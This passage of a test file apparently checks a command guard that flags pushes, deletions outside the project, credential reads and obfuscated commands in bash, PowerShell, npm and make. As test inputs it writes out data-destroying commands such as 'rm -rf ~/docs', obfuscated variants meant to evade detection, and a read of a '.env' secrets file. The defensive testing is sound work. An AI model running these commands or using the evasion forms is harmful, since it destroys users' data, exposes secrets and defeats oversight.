    "$out='dist/x'\n$text = @'\n# notes\n'@\nSet-Content notes.md $text",
    "$env:DATABASE_URL='postgres://localhost/app'; npx prisma migrate dev # 開発用",
    '& "$env:ProgramFiles\\Git\\cmd\\git.exe" status',
  ])('is not marked in PowerShell: %s', async (line) => {
    expect(await marks(line, true)).not.toContain('opaque');
  });
});

describe('what the attacks on the reading found', () => {
  const PUSH = 'git push origin feat/x';
  const OTHER = 'https://evil.example/x.git';
  beforeAll(() => {
    makeRepository(path('up/.git'), `[remote "origin"]\n\turl = ${OTHER}\n`);
    write('up/x.sh', 'cd ..\n');
    write('x.bat', 'git push origin main\r\n');
    write('hook.js', '#!/usr/bin/env node\n');
    write(
      'up/package.json',
      JSON.stringify({ scripts: { ship: PUSH, start: PUSH, test: PUSH, ok: 'vitest' } }),
    );
    write('long.js', "spawnSync('git', [\n  'push',\n  'origin',\n  'main',\n]);\n");
    write('text.js', 'execSync(`\n  git push origin main\n`);\n');
    write('long.py', 'subprocess.run([\n  "git",\n  "push",\n  "origin",\n])\n');
    write('args.js', "const args = ['push', 'origin'];\nspawnSync('git', args);\n");
  });
  afterAll(() => {
    for (const name of ['up', 'x.bat', 'hook.js', 'long.js', 'text.js', 'long.py', 'args.js'])
      rmSync(path(name), { recursive: true, force: true });
  });

  it.each([
    ["Start-Process git -ArgumentList 'push origin feat/x' -Wait", 'publish'],
    ['Start-Process git -ArgumentList push,-q,origin,feat/x -Wait', 'publish'],
    ["Start-Process cmd -ArgumentList '/c','rd /s /q C:\\Users\\me\\docs'", 'outside_delete'],
    [
      "Start-Process powershell -ArgumentList '-Command','Remove-Item -Recurse -Force C:/Users/me/docs'",
      'outside_delete',
    ],
    ['Remove-Item –Recurse –Force C:/Users/me/docs', 'outside_delete'],
    [`echo a # x\r${PUSH}`, 'publish'],
    ['cmd /c x', 'publish'],
    ['cmd /c "rd;/s;/q;C:\\Users\\me\\docs"', 'outside_delete'],
    ["[IO.File]::ReadAllText('.env')", 'credential'],
  ])('sees through PowerShell: %j', async (line, mark) => {
    expect(await marks(line, true)).toContain(mark);
  });

  it.each([
    [`echo 完了\u3000#12; ${PUSH}`, 'publish'],
    ['echo 完了\u3000#12; rm -rf ~/docs', 'outside_delete'],
    ['time -p rm -rf ~/docs', 'outside_delete'],
    ['function clean { rm -rf ~/docs; }; clean', 'outside_delete'],
    ['bash -c -x "rm -rf ~/docs"', 'outside_delete'],
    ['a[0]=1 rm -rf ~/docs', 'outside_delete'],
    ['{fd}>/dev/null rm -rf ~/docs', 'outside_delete'],
    ['/usr/bin/r[m] -rf ~/docs', 'opaque'],
    ['node long.js', 'publish'],
    ['node text.js', 'publish'],
    ['python long.py', 'publish'],
    ['node args.js', 'publish'],
    ['cd up; . ./x.sh; git push origin main', 'opaque'],
  ])('sees through bash: %j', async (line, mark) => {
    expect(await marks(line)).toContain(mark);
  });

  it.each([
    'npm --loglevel error run ship',
    'npm run --loglevel silent ship',
    'pnpm --reporter silent run ship',
    'npm run-s ship',
    'node --run=ship',
    'npm restart',
    'npm it',
  ])('shows the script that %s starts, or refuses', async (line) => {
    const found = await marks(`cd up && ${line}`);
    expect(found.includes('publish') || found.includes('opaque'), found.join()).toBe(true);
  });
  it('refuses a script that is not there, unless it may be missing', async () => {
    expect(await marks('npm run nothing')).toEqual(['opaque']);
    expect(await marks('npm run nothing --if-present')).toEqual([]);
    expect(await marks('npm pkg set scripts.x="git push"; npm run x')).toContain('opaque');
    expect(await marks('npm create vite@latest shop && cd shop && npm run build')).toEqual([]);
    expect(await marks(`bun run ${PUSH}`)).toEqual(['publish']);
    expect(await marks('yarn run rimraf ~/docs')).toEqual(['outside_delete']);
    expect(await marks('npm --loglevel error run build')).toEqual([]);
  });

  it.each([
    ['make ship', `ship:\n\techo a\n# text\n\t${PUSH}\n`],
    ['make ship', `ship:\n\techo a\nifndef X\n\t${PUSH}\nendif\n`],
    ['make ship', `ship: ; ${PUSH}\n`],
    ['make ship', `ship:\n\t${PUSH}\nship: build\nbuild:\n\techo b\n`],
    ['make', `.DEFAULT_GOAL := ship\nbuild:\n\techo b\nship:\n\t${PUSH}\n`],
    ['make ship-prod', `ship-%:\n\t${PUSH}\n`],
  ])('%s reads all of %j', async (line, text) => {
    write('Makefile', text);
    const { marks: found, git } = await read(line);
    rmSync(path('Makefile'));
    expect(found).toEqual(['publish']);
    expect(git?.pushDestinations).toEqual(['https://github.com/me/app.git']);
  });
  it('runs each line of a recipe where make was started', async () => {
    write('Makefile', `ship:\n\tcd up\n\t${PUSH}\nin:\n\tcd up && ${PUSH}\nok:\n\techo\n`);
    write('b.mk', `ok:\n\t${PUSH}\n`);
    expect((await read('make ship')).git?.pushDestinations).toEqual([
      'https://github.com/me/app.git',
    ]);
    expect((await read('make in')).git?.pushDestinations).toEqual([OTHER]);
    expect(await marks('make ok')).toEqual([]);
    for (const line of ['make -fb.mk ok', 'make --file=b.mk ok'])
      expect(await marks(line), line).toContain('publish');
    expect(await marks('make none')).toContain('opaque');
    rmSync(path('Makefile'));
    rmSync(path('b.mk'));
  });

  it.each([
    ["$d = 'packages/api'; Set-Location $d; npm ci; npm run out", ['irreversible', 'publish']],
    ['$root = Get-Location; Set-Location up; npm run ok; Set-Location $root; npm test', []],
    ['Start-Job { Set-Location $using:PWD; npm run build } | Out-Null; Start-Sleep 5', []],
    ["Start-Process npm.cmd -ArgumentList 'run','build' -WorkingDirectory (Get-Location)", []],
    ["Set-Location (Join-Path $PWD 'up'); npm run ok", []],
    ["foreach ($d in 'up') { Push-Location $d; npm run ok; Pop-Location }", []],
    ['npm run build; "built: dist/index.html"', []],
    ["'<title>x</title>' | Set-Content index.html", []],
    [`@'\n<script src="a/b.js"></script>\n'@ | Set-Content index.html\nnpm run build`, []],
    ["$a='push'; git $a", ['opaque']],
    ["$d = 'up'; $d += '/..'; Set-Location $d; npm run ok", ['opaque']],
    ["& 'a/b'", ['opaque']],
  ])('reads a folder or a text in PowerShell: %j', async (line, expected) => {
    expect(await marks(line, true)).toEqual(expected);
  });
  it.each([
    ['set -e; D=up; cd $D; npm run ok', []],
    ['set -e\nfor d in up; do\n  (cd $d && npm run ok)\ndone', []],
    ['ROOT=$PWD; cd up && npm run ok; cd "$ROOT"; npm test', []],
  ])('reads a folder in bash: %j', async (line, expected) => {
    expect(await marks(line)).toEqual(expected);
  });
});
